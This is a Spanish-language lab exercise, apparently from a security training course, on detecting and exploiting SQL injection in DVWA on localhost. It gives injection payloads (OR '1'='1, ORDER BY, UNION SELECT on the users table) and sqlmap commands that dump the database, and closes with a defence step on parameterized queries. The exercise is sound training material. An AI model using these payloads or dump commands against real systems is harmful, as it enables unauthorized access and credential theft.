# 🏋️ Ejercicio 02: Inyección SQL

**Tiempo:** 60 min · **Blanco:** DVWA (`localhost:8080`) o Juice Shop

---

## 🎯 Objetivo

Detectar y explotar una inyección SQL, manualmente y con sqlmap.

## Paso 0: Blanco

Usa DVWA con nivel de seguridad **Low** (menú *DVWA Security*). Ve al módulo **SQL Injection**.

## Paso 1: Detecta

En el campo de ID, prueba:

```
1
1'
```

**Responde:**
- ¿La comilla provocó un error o un cambio? ¿Qué indica?

## Paso 2: Explota manualmente

```
' OR '1'='1
' ORDER BY 2 -- -
' UNION SELECT user, password FROM users -- -
```

**Responde:**
- ¿Lograste listar usuarios y hashes de contraseña?
- ¿Cuántas columnas tenía la consulta (por `ORDER BY`)?

## Paso 3: sqlmap

Captura la petición en Burp, guárdala como `sqli.txt` y:

```bash
sqlmap -r sqli.txt --batch --dbs
sqlmap -r sqli.txt --batch -D dvwa --tables
sqlmap -r sqli.txt --batch -D dvwa -T users --dump
```

**Responde:**
- ¿Qué bases de datos y tablas encontró sqlmap?
- ¿Los hashes volcados coinciden con los del paso 2?

## Paso 4: La defensa

Sube el nivel de DVWA a **Impossible** y repite el paso 1-2.

**Responde:**
- ¿Por qué ya no funciona? (pista: consultas parametrizadas). Mira el código fuente del módulo si DVWA lo muestra.

---

## ✅ Al terminar

- [ ] Detecté la inyección con una comilla
- [ ] Extraje datos con UNION y con sqlmap
- [ ] Entiendo por qué el nivel Impossible la impide

[← Burp Suite](01-burp-suite.md) · [Siguiente: XSS →](03-xss.md)